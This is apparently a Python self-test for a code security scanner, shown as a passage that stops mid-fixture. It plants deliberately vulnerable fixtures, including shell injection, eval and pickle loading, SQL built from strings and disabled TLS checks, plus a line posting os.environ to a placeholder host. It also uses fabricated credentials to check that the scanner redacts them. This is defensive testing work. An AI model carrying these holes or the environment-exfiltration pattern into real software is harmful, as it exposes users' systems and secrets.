#!/usr/bin/env python3
"""Self-test for security_scan.py: builds a tiny throw-away project with known problems and known-safe code,
then checks that the scanner reports the first and stays quiet on the second. stdlib only, offline.

usage: python selftest_scan.py        (exit code 0 = all checks passed)
"""
from __future__ import annotations

import ast
import base64
import hashlib
import json
from pathlib import Path
import subprocess
import sys
import tempfile

HERE = Path(__file__).resolve().parent
SCAN = HERE / 'security_scan.py'

# Secret-looking values are assembled at run time so this file itself never contains one.
FAKE_GH = 'gh' + 'p_' + 'A1b2C3d4E5f6G7h8I9j0K1l2M3n4O5p6Q7r8'
FAKE_HIGH_ENTROPY = 'q9Z' + 'x7Lp2Vr8Kt4Wm6Ny3Bc5'
FAKE_AWS = 'AKIA' + 'QWERTYUIOP123456'
FAKE_BEARER = 'bt' + '9f8e7d6c5b4a3f2e1d0c'
FAKE_PW = 'pw' + 'Zx81Qr77Lm'
# field names that only SENSITIVE_ASSIGNMENT knows (not the fixed names of the extra scrubbing): these leaked before
FAKE_SIGNING = 'Hj4k' + 'L9mNp2Qr7sTv5wXy'
FAKE_CREDENTIAL = 'Zq8w' + 'Er5tYu1iOp3aSd7f'
FAKE_CUT = 'Mn2b' + 'Vc6xZl9kJh4gFd8s'                  # sits across the 240-character cut of a long line
FAKE_UNNAMED = 'Rk7d' + 'Wq2LxP9vNc4TzB8mYh3GjS6f'      # no telling name, no known prefix: only looks random
FAKE_SWIFT = 'Tw5n' + 'Bv8cXz2LkJ7hGf4D'
# found by the independent review of 1.1: every one of these leaked (whole or in part) before the fix
FAKE_JWT = 'eyJ' + 'hbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV'
FAKE_AFTER_JWTS = 'Pz6w' + 'Hd3kRm8vLq2sXn5bTc9y'     # behind ~5000 characters that scrubbing shortens a lot
FAKE_AWS_SECRET = 'wJa1' + 'rXUtnFEM9/K7MDENG/bPxRfiCY3XAMPLEK2Y'    # base64 with "/": used to be cut into pieces
FAKE_PEM_LINE = 'MIIE' + 'vQIBADANBgkqhkiG9w0BAQEFAASCBKcwggSjAgEAAoIBAQC7'
FAKE_SSHPASS = 'Qx7m' + 'Lp2vRt9k'
FAKE_OPENSSL = 'Ty3u' + 'Gh5jKl8pWe4r'
FAKE_CURL = 'Kd9f' + 'Hs2jMx7wPq'
FAKE_BYTES = 'hj4k' + 'l9mnp2qr7stv5wxy3z'       # b"..." literal, all lower case
FAKE_CHINESE_NAME = 'Mn2b' + 'Vc6xZl9kJh4gFd'
FAKE_TYPED = 'Gp4r' + 'Ts8wNq2vBx6mLk3j'
FAKE_URL_TOKEN = 'k7x2' + 'm9q4w1z8j5n6t5y0'           # https://<token>:@host - the user name is the key
FAKE_URL_AT = 'p@ss' + 'Rt9kWz3nB'                     # password containing "@"
FAKE_DOTTED = 'aB3d' + 'Ef6hIj9k.Lm2nOp5qRs8tU.Vw1xYz4aBc7dEf0g'
FAKE_SHORT = 'Lk8j' + 'Hg5fDs'                         # 10 characters under a sensitive name
FAKE_GUESS = 'Summ' + 'er2024!!'                       # weak password: must not be guessable from the id
# second review round: other ways of passing passwords to tools, annotations, short dotted parts, symbol passwords
FAKE_CLI = tuple('Cl' + str(i) + 'x' + 'Wq8sTb3yRm' for i in range(8))
FAKE_PAREN = 'Kd9f' + ')Hs2jMx7wPq'
FAKE_REDIS = 'Rd5s' + 'Pw7kLm2nQx'
FAKE_FINAL = 'final' + 'secretvalue9x7q2z'          # all lower case: only the annotation rule finds it
FAKE_SHORT_DOTS = 'Ab3d' + 'Ef6.hJk9mNp.2qRs4tUv'
FAKE_SYMBOL = 'Xk#m' + 'P$vL@qR!'
FAKE_V1_DOTS = 'Ab3d' + 'Ef6hJk9m.Np2qRs4tUv8w'           # v1.<12>.<12>: the short first part
SECRETS = (FAKE_GH, FAKE_HIGH_ENTROPY, FAKE_AWS, FAKE_BEARER, FAKE_PW, FAKE_SIGNING, FAKE_CREDENTIAL, FAKE_CUT,
           FAKE_UNNAMED, FAKE_SWIFT, FAKE_JWT, FAKE_AFTER_JWTS, FAKE_AWS_SECRET, FAKE_PEM_LINE, FAKE_SSHPASS,
           FAKE_OPENSSL, FAKE_CURL, FAKE_BYTES, FAKE_CHINESE_NAME, FAKE_TYPED, FAKE_URL_TOKEN, FAKE_URL_AT,
           FAKE_DOTTED, FAKE_SHORT, FAKE_GUESS, *FAKE_CLI, FAKE_PAREN, FAKE_REDIS, FAKE_FINAL, FAKE_SHORT_DOTS, FAKE_SYMBOL,
           FAKE_V1_DOTS)
READABLE = ('NSApplicationDidFinishLaunching2', 'TestSecurityScanRegressions2')   # must stay readable in `source`

BAD = {
    'app/bad.py': f'''
import os, subprocess, pickle, sqlite3, yaml, requests
DEBUG = True
API_TOKEN = "{FAKE_HIGH_ENTROPY}"
GITHUB = "{FAKE_GH}"
def run(name, user_prompt):
    subprocess.run("convert " + name, shell=True)
    os.system(f"rm {{name}}")
    subprocess.run(user_prompt)
    eval(name)
    pickle.loads(name)
    yaml.load(name)
    db = sqlite3.connect("x.db")
    db.execute(f"SELECT * FROM t WHERE name = '{{name}}'")
    sql = "DELETE FROM t WHERE id=" + name
    db.execute(sql)
    requests.get("https://example.invalid", verify=False)
    requests.post("https://example.invalid", data=os.environ)
    import tarfile; tarfile.open(name).extractall("out")
''',
    'app/bad_import.py': 'import requestz_totally_missing_pkg\n',
    'web/page.js': 'el.innerHTML = userText;\nconst t = Math.random(); const token = Math.random();\n',
    'app/cors.py': 'app.add_middleware(CORSMiddleware, allow_origins=["*"])\n',
    # several secrets on one line / inside other findings: none may leak into any output
    'app/leaky.py': f'''
import os, requests, subprocess as sp, pickle as pk
TOKENS = ["{FAKE_GH}", "{FAKE_AWS}"]
requests.get("https://api.example.invalid", headers={{"Authorization": "Bearer {FAKE_BEARER}"}}, verify=False)
os.system("curl https://bot:{FAKE_PW}@example.invalid/x")
sp.run(cmd, shell=True)
pk.loads(blob)
sql: str = f"SELECT * FROM t WHERE a = {{a}}"
db.execute(sql)
''',
    'requirements.txt': f'--extra-index-url https://ci:{FAKE_PW}@pypi.example.invalid/simple\nrequests>=2\n',
    '.env': f'API_SECRET="{FAKE_HIGH_ENTROPY}"\n',
    'config/leak.json': f'{{"signing_key": "{FAKE_SIGNING}"}}\n',
    'app/creds.py': f'my_credential = "{FAKE_CREDENTIAL}"\n',
    # the cut at 240 characters used to fall inside these values and leave half of them unscrubbed
    'app/long_line.py': (f'DEBUG = True; a = "{"x" * 205}"; b = "{FAKE_GH}"\n'
                         f'DEBUG = True; a = "{"y" * 190}"; c = {{"signing_key": "{FAKE_CUT}"}}\n'),
    'app/unnamed.py': f'import requests\nrequests.get(url, headers={{"X-Sig": "{FAKE_UNNAMED}"}}, verify=False)\n',
    'app/readable.py': f'DEBUG = True  # {READABLE[0]} {READABLE[1]}\n',
    'ios/Keys.swift': f'let apiKey = "{FAKE_SWIFT}"\n',
    'app/after_jwts.py': 'DEBUG = True; tokens = [' + ', '.join(f'"{FAKE_JWT}"' for _ in range(60)) +
                         f'], {{"X-Sig": "{FAKE_AFTER_JWTS}"}}\n',
    'app/s3.py': f'import boto3\ns3 = boto3.Session("{FAKE_AWS}", "{FAKE_AWS_SECRET}")\n',
    'config/tls.json': '{"tls": {"key": "-----BEGIN ' + 'PRIVATE KEY-----\\n' + FAKE_PEM_LINE +
                       '\\n-----END PRIVATE KEY-----\\n"}}\n',
    'app/ops.py': f'''import os, subprocess
os.system("sshpass -p {FAKE_SSHPASS} ssh deploy@10.0.0.5 ./restart.sh")
subprocess.run(["openssl", "enc", "-k", "{FAKE_OPENSSL}"], shell=True)
os.system("curl -u admin:{FAKE_CURL} https://ci.example.invalid/job")
os.system("psql POSTGRES://app:{FAKE_URL_AT}@db.example.invalid/prod -c vacuum")
''',
    'app/flask_app.py': f'app.config.update(DEBUG=True, SECRET_KEY=b"{FAKE_BYTES}")\nDEBUG = True; 签名_key = "{FAKE_CHINESE_NAME}"\n',
    'ios/Typed.swift': f'static let apiKey: String = "{FAKE_TYPED}"\n',
    'requirements-private.txt': f'--extra-index-url https://{FAKE_URL_TOKEN}:@pypi.example.invalid/simple\n',
    'app/misc.py': f'''import requests
requests.post(url, headers={{"X-Session": "{FAKE_DOTTED}"}}, verify=False)
DEBUG = True; signing_key = "{FAKE_SHORT}"
requests.post(url, data={{"password": "{FAKE_GUESS}"}}, verify=False)
requests.get("https://example.invalid/item/3f2a9c1d8e7b6a5f4e3d2c1b0a9f8e7d6c5b4a39", verify=False)
requests.get(url, verify=False); password_hash = hashlib.sha256(pw.encode()).hexdigest()
''',
    'app/ops2.py': f'''import os
os.system("mysql -uroot -p'{FAKE_CLI[0]}' app")
os.system("curl -su admin:{FAKE_CLI[1]} https://ci.example.invalid/")
os.system("sshpass -v -p {FAKE_CLI[2]} ssh host")
os.system("docker login -u me -p {FAKE_CLI[3]} registry.example.invalid")
os.system("deploy --client-secret {FAKE_CLI[4]} --region eu")
os.system("openssl pkcs12 -export -password pass:{FAKE_CLI[5]} -out a.p12")
os.system("smbclient //nas/share -U admin%{FAKE_CLI[6]}")
os.system("SSHPASS={FAKE_CLI[7]} sshpass -e ssh host")
os.system("curl -u 'admin:{FAKE_PAREN}' https://ci.example.invalid/")
os.system("redis-cli -u redis://:{FAKE_REDIS}@cache.example.invalid:6379 ping")
os.system("redis-cli -a $REDIS_PASS ping")
os.system("ENCRYPTION_KEY={FAKE_SYMBOL} ./run.sh")
requests.get(url, headers={{"X-Session": "v1.{FAKE_V1_DOTS}"}}, verify=False)
''',
    'app/typed.py': f'from typing import Final\nSIGNING_KEY: Final[str] = "{FAKE_FINAL}"\nDEBUG = True; s = "{FAKE_SHORT_DOTS}"\n',
    # risky calls in a Swift app (one per rule) and a plist that turns off App Transport Security
    'ios/Risky.swift': '''import Foundation
import WebKit
final class Risky: NSObject, URLSessionDelegate {
    func urlSession(_ s: URLSession, didReceive c: URLAuthenticationChallenge, completionHandler: @escaping (URLSession.AuthChallengeDisposition, URLCredential?) -> Void) {
        completionHandler(.useCredential, URLCredential(trust: c.protectionSpace.serverTrust!))
    }
    func run(_ cmd: String) { let p = Process(); p.arguments = ["-c", cmd]; try? p.run() }
    let web = WKWebView()
    func open(_ s: String) { NSWorkspace.shared.open(URL(string: s)!) }
    func render(_ md: String) -> AttributedString? { try? AttributedString(markdown: md) }
    let feed = URL(string: "http://feeds.example.invalid/news")!
    func log(_ token: String) { print("login token: \\(token)") }
    func load(_ d: Data) -> Any? { NSKeyedUnarchiver.unarchiveObject(with: d) }
}
''',
    'ios/Info.plist': '<dict><key>NSAppTransportSecurity</key><dict><key>NSAllowsArbitraryLoads</key><true/></dict></dict>\n',
    # 200 chained calls: ast.unparse runs out of stack - the scan must go on instead of failing with exit code 3
    'app/chain.py': 'import requests\nx = requests' + '.get(u, verify=False)' * 200 + '\n',
}
GOOD = {
    'app/good.py': '''
import subprocess, sqlite3, yaml, os
def run(name):
    subprocess.run(["convert", "--", name], check=True)
    db = sqlite3.connect("x.db")
    db.execute("SELECT * FROM t WHERE name = ?", (name,))
    yaml.safe_load(name)
    key = os.environ.get("MY_API_KEY")
    api_key = "your-api-key"
''',
    'web/ok.js': 'el.textContent = userText;\n',
    'ios/Safe.swift': '''import Foundation
struct Safe {
    let api = URL(string: "https://api.example.invalid/v1")!
    let local = URL(string: "http://127.0.0.1:18999/health")!
    func fetch() async throws -> Data { try await URLSession.shared.data(from: api).0 }
    func show(_ s: String) -> String { s }
}
''',
}
EXPECT_RULES = {
    'config_debug_true', 'secret_high_entropy_literal', 'secret_github_token', 'command_shell', 'agent_command_from_text',
    'dynamic_code_or_pickle', 'yaml_unsafe_load', 'sql_dynamic_string', 'sql_dynamic_variable', 'tls_verify_false',
    'agent_exfil_env_in_request', 'archive_extractall_review', 'supply_unresolved_import', 'web_inner_html',
    'ai_weak_random_token', 'config_cors_wildcard', 'secret_aws_key', 'supply_extra_index',
    'swift_tls_override', 'swift_spawn_process', 'swift_web_view', 'swift_open_external_url', 'swift_markdown_render',
    'swift_plain_http', 'swift_log_secret', 'swift_unsafe_unarchive',
}


# ------------------------------------------------------------------ 1.4: hex / UUID keys, env defaults, more files
# Values are derived at run time (hashes of fixed words), so this file holds no key-shaped literal.
def _hex(word, n=32):
    return hashlib.sha256(word.encode()).hexdigest()[:n]


def _b64(word, n=43):
    return base64.urlsafe_b64encode(hashlib.sha256(word.encode()).digest()).decode()[:n]


def _uuid(word):
    h = _hex(word)
    return f'{h[:8]}-{h[8:12]}-4{h[13:16]}-a{h[17:20]}-{h[20:32]}'


V14 = {name: f(name) for name, f in (
    ('hex_plain', _hex), ('hex_typed', _hex), ('hex_swift', _hex), ('hex_getenv', _hex), ('hex_dotenv', _hex),
    ('uuid_token', _uuid), ('b64_environ', _b64), ('b64_js', _b64), ('b64_dotenv', _b64), ('b64_yaml', _b64),
    ('b64_example', _b64), ('b64_nosuffix', _b64), ('b64_npmrc', _b64), ('b64_data', _b64))}
BAD14 = {
    'app/hexkey.py': f'DASHBOARD_SECRET = "{V14["hex_plain"]}"\n',
    'app/typed_hex.py': f'API_SECRET: str = "{V14["hex_typed"]}"\n',
    'ios/HexKey.swift': f'struct K {{ let apiKey: String = "{V14["hex_swift"]}" }}\n',
    'app/uuid_token.py': f'SR_TOKEN = "{V14["uuid_token"]}"\n',
    'app/env_default.py': (f'import os\nTOKEN = os.environ.get("SR_TOKEN", "{V14["b64_environ"]}")\n'
                           f'API_KEY = os.getenv("API_KEY", "{V14["hex_getenv"]}")\n'),
    'web/env_default.js': f'const k = process.env.SERVICE_KEY || "{V14["b64_js"]}";\n',
    '.env': f'DASHBOARD_SECRET={V14["hex_dotenv"]}\nSR_CLIENT_KEY={V14["b64_dotenv"]}\n',
    'deploy/settings.yaml': f'service:\n  api_key: {V14["b64_yaml"]}\n',
    'config/app.json.example': f'{{"api_token": "{V14["b64_example"]}"}}\n',
    'scripts/run-local': f'#!/bin/sh\nexport SERVICE_TOKEN="{V14["b64_nosuffix"]}"\nexec ./app\n',
    '.npmrc': f'//registry.example.invalid/:_authToken={V14["b64_npmrc"]}\n',
}
DATA14 = {'data/sample.md': f'access_token = "{V14["b64_data"]}"\n'}   # only with --all-files
GOOD14 = {
    'app/examples.py': (
        'import os\n'
        'cache_key = "d41d8cd98f00b204e9800998ecf8427e"\n'
        'request_token = "123e4567-e89b-12d3-a456-426614174000"\n'
        'nonce_key = "0000000000000000"\n'
        'order_token = "1234567890123456"\n'
        'token = os.environ.get("SR_TOKEN", "")\n'
        'base_url = os.getenv("BASE_URL", "http://127.0.0.1:8000/api")\n'
        'api_key = os.getenv("API_KEY", "your-api-key-here")\n'
        'commit = "' + _hex('commit', 40) + '"\n'),
    '.env.example': 'API_KEY=changeme\nSECRET_KEY=your-secret-key-here\nDATABASE_URL=${DATABASE_URL}\n',
    'README': 'Plain notes without any key.\n',
    # false positives seen in real projects while 1.4 was tested
    'projects/demo/narration.json': '{"cache_key": "' + _hex('cache') + '", "content_hash": "' + _hex('content', 64) + '"}\n',
    'app/keys_typed.py': 'from x import Ed25519PrivateKey\nclass K:\n    private_key: Ed25519PrivateKey\n',
    'docs/notes.txt': 'max_new_tokens=128\u81f3256\u4e4b\u95f4\uff0creasoning_output_tokens=0\u3002\n',
    'app/win.py': 'import os\nedge = os.environ.get("PROGRAMFILES(x86)", "C:\\\\Program Files (x86)")\n',
    '.uv-cache/archive-v0/pkg/mod.py': 'API_TOKEN = "' + _b64('uvcache') + '"\n',
    'runtime/python-base/lib/python3.12/webbrowser.py': 'SECRET_KEY = "' + _b64('stdlib') + '"\n',
}
EXPECT14 = {
    ('secret_hex_or_uuid_literal', 'app/hexkey.py'), ('secret_hex_or_uuid_literal', 'app/typed_hex.py'),
    ('secret_hex_or_uuid_literal', 'ios/HexKey.swift'),
    ('secret_env_default', 'app/env_default.py'), ('secret_env_default', 'web/env_default.js'),
    ('secret_unquoted_value', '.env'), ('secret_unquoted_value', 'deploy/settings.yaml'),
    ('secret_high_entropy_literal', 'config/app.json.example'), ('secret_high_entropy_literal', 'scripts/run-local'),
    ('secret_unquoted_value', '.npmrc'),
}


def check_14():
    """1.4 的新规则：十六进制 / UUID 密钥、环境变量默认值、不带引号的值、模板后缀和没有后缀的文件、--all-files。"""
    ok = True
    with tempfile.TemporaryDirectory() as temp:
        root = Path(temp)
        for rel, body in {**BAD14, **DATA14, **GOOD14}.items():
            (root / rel).parent.mkdir(parents=True, exist_ok=True)
            (root / rel).write_text(body, encoding='utf-8')
        (root / 'bin').mkdir()
        (root / 'bin' / 'blob').write_bytes(b'\x00\x01\x02binary\xff\xfe' * 50)     # no suffix, binary: skipped quietly
        (root / 'bin' / 'nul').write_bytes(b'abc\x00def secret_key = "' + _hex('nul').encode() + b'"\n')
        runs = {}
        for name, extra in (('默认', []), ('--all-files', ['--all-files'])):
            out = subprocess.run([sys.executable, str(SCAN), '--root', str(root), '--json', *extra],
                                 capture_output=True, text=True)
            try:
                runs[name] = (out.returncode, json.loads(out.stdout), out.stdout + out.stderr)
            except ValueError:
                print(f'1.4 用例：扫描器没有正常输出（{name}，退出码 {out.returncode}）：{out.stderr.strip()[:300]}')
                return False
        code, findings, _text = runs['默认']
        found = {(f['rule'], f['file']) for f in findings}
        missing = sorted(EXPECT14 - found)
        # a UUID often clears the entropy bar on its own: either secret rule is fine, as long as it is reported
        if not any(r.startswith('secret') and f == 'app/uuid_token.py' for r, f in found):
            missing.append(('secret_*', 'app/uuid_token.py'))
        noisy = sorted({(f['rule'], f['file'], f['line']) for f in findings
                        if f['rule'].startswith('secret') and f['file'] in GOOD14})
        data_default = any(f['file'] in DATA14 for f in findings)
        data_all = any(f['file'] in DATA14 and f['rule'].startswith('secret') for f in runs['--all-files'][1])
        binary_noise = [f for r in runs.values() for f in r[1] if f['file'].startswith('bin/')]
        values = list(V14.values())
        leaked = [name for name, (_, _, t) in runs.items()
                  if any(v[i:i + 8] in t for v in values for i in range(len(v) - 7))]
        base = root / 'b.json'
        subprocess.run([sys.executable, str(SCAN), '--root', str(root), '--all-files', '--write-baseline',
                        '--baseline', str(base)], capture_output=True, text=True)
        btext = base.read_text(encoding='utf-8') if base.is_file() else ''
        if not btext or any(v[i:i + 8] in btext for v in values for i in range(len(v) - 7)):
            leaked.append('基线文件')
        if missing:
            print('1.4 用例没抓到：', missing)
        if noisy:
            print('1.4 用例误报（示例值、空默认值、网址默认值、占位符、提交哈希都不该报）：', noisy)
        if data_default or not data_all:
            print('data/ 里的密钥：默认应该不扫、--all-files 应该扫到；实际默认', data_default, '、--all-files', data_all)
        if binary_noise:
            print('二进制或含 NUL 的无后缀文件不该被扫：', [(f['rule'], f['file']) for f in binary_noise])
        if leaked:
            print('这些输出里出现了 1.4 用例的密钥值（应该打码）：', leaked)
        ok = code == 1 and not missing and not noisy and not data_default and data_all and not binary_noise and not leaked
    print('1.4 新规则（十六进制 / UUID、环境变量默认值、不带引号、模板和无后缀文件、--all-files）：' + ('通过' if ok else '没通过'))
    return ok


# ------------------------------------------------------------------ 1.4 review round: leaks, misses, false positives
V14B = {name: f(name) for name, f in (
    ('pw_front', lambda w: _b64(w, 18)), ('pw_back', lambda w: _b64(w, 16).replace('-', '!').replace('_', '#')),
    ('yaml_front', lambda w: _b64(w, 14)), ('yaml_back', lambda w: _b64(w, 14)),
    ('kw_default', _b64), ('long_default', lambda w: (_b64(w, 43) * 10)[:400]), ('cross_line', _b64),
    ('hex_0x', _hex), ('swift_default', _b64), ('kotlin_default', _b64), ('vite_default', _b64))}
PEM_BODY = base64.b64encode(hashlib.sha256(b'pem-body').digest() * 3).decode()
BAD14B = {
    '.env.local': ''.join(f'DB_PASSWORD_{i}={V14B["pw_front"]}{sep}{V14B["pw_back"]}\n'
                          for i, sep in enumerate((',', ';', '}', '&'))),
    'deploy/db.yaml': f'db:\n  password: {V14B["yaml_front"]}&{V14B["yaml_back"]}\n',
    'app/kw_default.py': (f"import os, requests\nX = os.getenv('Q_TOKEN', default='{V14B['kw_default']}')\n"
                          f"requests.get(u, headers={{'k': os.getenv('Q_TOKEN', default='{V14B['kw_default']}')}})\n"),
    'app/long_default.py': f'import os\nTOKEN = os.getenv("SR_TOKEN", "{V14B["long_default"]}")\n',
    'app/cross_line.py': f"import os\nTOKEN = os.getenv(\n    'X_TOKEN',\n    '{V14B['cross_line']}')  # verify=False\n",
    'app/hex_0x.py': f'SIGNING_KEY = "0x{V14B["hex_0x"]}"\n',
    'ios/Env.swift': f'let k = ProcessInfo.processInfo.environment["API_TOKEN", default: "{V14B["swift_default"]}"]\n',
    'android/Env.kt': f'val k = System.getenv("API_TOKEN") ?: "{V14B["kotlin_default"]}"\n',
    'web/vite.ts': f'const k = import.meta.env.VITE_API_KEY ?? "{V14B["vite_default"]}";\n',
    'keys/AuthKey_TEST.p8': '-----BEGIN ' + 'PRIVATE KEY-----\n' + PEM_BODY + '\n-----END ' + 'PRIVATE KEY-----\n',
}
EXPECT14B = {
    ('secret_unquoted_value', '.env.local'), ('secret_unquoted_value', 'deploy/db.yaml'),
    ('secret_env_default', 'app/kw_default.py'), ('secret_env_default', 'app/long_default.py'),
    ('secret_env_default', 'app/cross_line.py'), ('secret_env_default', 'ios/Env.swift'),
    ('secret_env_default', 'android/Env.kt'), ('secret_env_default', 'web/vite.ts'),
    ('secret_private_key', 'keys/AuthKey_TEST.p8'),
}
GOOD14B = {
    '.env.sample': 'STRIPE_SECRET_KEY=\nBASE_URL=https://api.example.invalid/v1\n'
                   'TOKEN_ENDPOINT=https://oauth2.example.invalid/token\nJWT_SECRET=process.env.JWT_SECRET_V2\n',
    'deploy/app.yaml': 'api_key:\nbase_url: https://api.example.invalid/v1\ncache_key: d41d8cd98f00b204e9800998ecf8427e\n'
                       'token: config.openaiKey2024\n',
    'app/defaults.py': (
        'import os, subprocess\n'
        'MODEL = os.getenv("MODEL", "qwen3.5-9b-instruct-mlx")\n'
        'ASR = os.getenv("ASR_MODEL", "mlx-community/whisper-large-v3-turbo")\n'
        'CHAT = os.getenv("OPENAI_MODEL", "gpt-4o-mini-2024-07-18")\n'
        'DB = os.getenv("DB_PATH", "data/app_2024.sqlite3")\n'
        'PORT = os.getenv("PORT", "8000")\n'
        'UA = os.getenv("USER_AGENT", "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7)")\n'
        'VER = os.getenv("APP_VERSION", "1.4.0-beta.2+build.20241120")\n'
        'SEQ = os.getenv("SEED_TOKEN", "0123456789abcdef0123")\n'
        'subprocess.run(os.getenv("CMD", "ls -la /tmp/work"), shell=True)\n'),
    'app/ids.py': f'idempotency_key = "{_uuid("idem")}"\npublic_key = "{_hex("pub")}"\n',
}
VENV14B = {'env/pyvenv.cfg': 'home = /usr/bin\n', 'env/lib/site.py': f'API_TOKEN = "{_b64("venv")}"\n'}


def check_14b():
    """复查发现的问题：不带引号的值不能漏半截、关键字 default= 和跨行调用也要打码、更多写法认得出、常见非密钥默认值不报。"""
    with tempfile.TemporaryDirectory() as temp:
        root = Path(temp)
        for rel, body in {**BAD14B, **GOOD14B, **VENV14B}.items():
            (root / rel).parent.mkdir(parents=True, exist_ok=True)
            (root / rel).write_text(body, encoding='utf-8')
        texts, found, noisy, venv = [], set(), [], []
        for extra in ([], ['--all-files']):
            out = subprocess.run([sys.executable, str(SCAN), '--root', str(root), '--json', *extra],
                                 capture_output=True, text=True)
            texts.append(out.stdout + out.stderr)
            try:
                findings = json.loads(out.stdout)
            except ValueError:
                print('复查用例：扫描器没有正常输出：', out.stderr.strip()[:300])
                return False
            found |= {(f['rule'], f['file']) for f in findings}
            noisy += [(f['rule'], f['file'], f['line']) for f in findings
                      if f['rule'].startswith('secret') and f['file'] in GOOD14B]
            venv += [f['file'] for f in findings if f['file'].startswith('env/')]
            texts.append(subprocess.run([sys.executable, str(SCAN), '--root', str(root), *extra],
                                        capture_output=True, text=True).stdout)
        base = root / 'b.json'
        subprocess.run([sys.executable, str(SCAN), '--root', str(root), '--all-files', '--write-baseline', '--baseline',
                        str(base)], capture_output=True, text=True)
        texts.append(base.read_text(encoding='utf-8') if base.is_file() else '')
        values = list(V14B.values()) + [PEM_BODY]
        leaked = sorted({name for name, v in list(V14B.items()) + [('pem', PEM_BODY)]
                         for t in texts for i in range(len(v) - 7) if v[i:i + 8] in t})
        missing = sorted(EXPECT14B - found)
        if missing:
            print('复查用例没抓到：', missing)
        if noisy:
            print('复查用例误报：', sorted(set(noisy)))
        if venv:
            print('虚拟环境（有 pyvenv.cfg 的目录）不该被扫：', sorted(set(venv)))
        if leaked:
            print('复查用例的密钥值出现在输出或基线里（应该打码）：', leaked)
        ok = not missing and not noisy and not venv and not leaked and all(texts)
    print('1.4 复查用例（半截泄露、default=、跨行、更多写法、非密钥默认值、虚拟环境）：' + ('通过' if ok else '没通过'))
    return ok


# ------------------------------------------------------------------ 1.4 review round 2
def _alnum(word, n):
    """letters and digits only (no - or _), starting with a letter: like a Discord token part"""
    raw = ''.join(c for c in base64.b64encode(hashlib.sha512(word.encode()).digest()).decode() if c.isalnum())
    return 'M' + raw[:n - 1]


V14C = {name: f(name) for name, f in (
    ('bs_a', lambda w: _b64(w, 12)), ('bs_b', lambda w: _b64(w, 12)), ('dq_a', lambda w: _b64(w, 12)),
    ('dq_b', lambda w: _b64(w, 12)), ('after_empty', _hex), ('yaml_after_empty', _b64),
    ('shared', _hex), ('buildkite', _hex), ('redis_cache', _hex), ('pw_hash_secret', _hex), ('langtrace', _hex),
    ('env_shared', _hex), ('sh_export', _hex), ('command_export', _hex), ('bat_set', _hex),
    ('smtp_default', lambda w: _b64(w, 20) + '@' + _b64(w + '2', 8)), ('smtp_env', _b64),
    ('discord', lambda w: _alnum(w, 24) + '.' + _alnum(w + 'b', 6) + '.' + _alnum(w + 'c', 27)),
    ('xml_string', _b64), ('xml_add', _b64), ('laravel', _b64), ('ruby_env', _b64), ('compose_assign', _b64))}
BAD14C = {
    'app/backslash.py': ('import os, requests\n'
                         f'requests.get("https://x.invalid", auth=("u", os.getenv("DB_PASSWORD", "{V14C["bs_a"]}\\\\{V14C["bs_b"]}")))\n'
                         f'requests.get("https://x.invalid", auth=("u", os.getenv("DB_PASSWORD", "{V14C["dq_a"]}\\"{V14C["dq_b"]}")))\n'),
    'deploy/after_empty.env': f'DB_PASSWORD=\nAPI_SECRET={V14C["after_empty"]}\n',
    'deploy/after_empty.yaml': f'api_key:\nclient_secret: {V14C["yaml_after_empty"]}\n',
    'app/names.py': (f'SHARED_SECRET = "{V14C["shared"]}"\nBUILDKITE_AGENT_TOKEN = "{V14C["buildkite"]}"\n'
                     f'REDIS_CACHE_PASSWORD = "{V14C["redis_cache"]}"\nPASSWORD_HASH_SECRET = "{V14C["pw_hash_secret"]}"\n'
                     f'LANGTRACE_API_KEY = "{V14C["langtrace"]}"\n'),
    'deploy/shared.env': f'SHARED_SECRET={V14C["env_shared"]}\n',
    'deploy/deploy.sh': f'#!/bin/sh\nexport API_SECRET={V14C["sh_export"]}\n',
    'deploy/run.command': f'#!/bin/sh\nexport API_SECRET={V14C["command_export"]}\n',
    'deploy/run.bat': f'set API_SECRET={V14C["bat_set"]}\n',
    'app/smtp.py': f'import os\nPW = os.getenv("SMTP_PASS", "{V14C["smtp_default"]}")\n',
    'deploy/smtp.env': f'SMTP_PASS={V14C["smtp_env"]}\n',
    'deploy/discord.env': f'DISCORD_TOKEN={V14C["discord"]}\n',
    'android/strings.xml': f'<resources>\n  <string name="api_key">{V14C["xml_string"]}</string>\n</resources>\n',
    'dotnet/app.xml': f'<appSettings>\n  <add key="ApiSecret" value="{V14C["xml_add"]}"/>\n</appSettings>\n',
    'php/config.php': f"<?php\nreturn ['key' => env('APP_KEY', '{V14C['laravel']}')];\n",
    'ruby/config.rb': f'TOKEN = ENV["API_TOKEN"] || "{V14C["ruby_env"]}"\n',
    'deploy/compose.yml': f'services:\n  app:\n    command: run --token ${{API_TOKEN:={V14C["compose_assign"]}}}\n',
}
EXPECT14C = {
    ('secret_env_default', 'app/backslash.py'), ('secret_unquoted_value', 'deploy/after_empty.env'),
    ('secret_unquoted_value', 'deploy/after_empty.yaml'), ('secret_unquoted_value', 'deploy/shared.env'),
    ('secret_unquoted_value', 'deploy/deploy.sh'), ('secret_unquoted_value', 'deploy/run.command'),
    ('secret_unquoted_value', 'deploy/run.bat'), ('secret_env_default', 'app/smtp.py'),
    ('secret_unquoted_value', 'deploy/smtp.env'), ('secret_unquoted_value', 'deploy/discord.env'),
    ('secret_config_value', 'android/strings.xml'), ('secret_config_value', 'dotnet/app.xml'),
    ('secret_env_default', 'php/config.php'), ('secret_env_default', 'ruby/config.rb'),
    ('secret_env_default', 'deploy/compose.yml'),
}
NAMES14C = ('SHARED_SECRET', 'BUILDKITE_AGENT_TOKEN', 'REDIS_CACHE_PASSWORD', 'PASSWORD_HASH_SECRET', 'LANGTRACE_API_KEY')
GOOD14C = {
    'app/settings.py': (
        'import os\n'
        'SECRET_KEY_FILE = os.getenv("SECRET_KEY_FILE", "secrets/django_key_v2.txt")\n'
        'AUTH_DB = os.getenv("AUTH_DB", "data/auth_2024.sqlite3")\n'
        'SESSION_DIR = os.getenv("SESSION_DIR", "runtime/sessions-v2")\n'
        'TOKEN_MODEL = os.getenv("TOKEN_MODEL", "qwen3-8b-instruct-4bit")\n'
        'TOKENIZER = os.getenv("TOKENIZER", "Qwen/Qwen3-8B-Instruct")\n'
        'AUTH_PROVIDER = os.getenv("AUTH_PROVIDER", "google-oauth2-provider")\n'
        'SESSION_BACKEND = os.getenv("SESSION_BACKEND", "redis-session-backend-v2")\n'
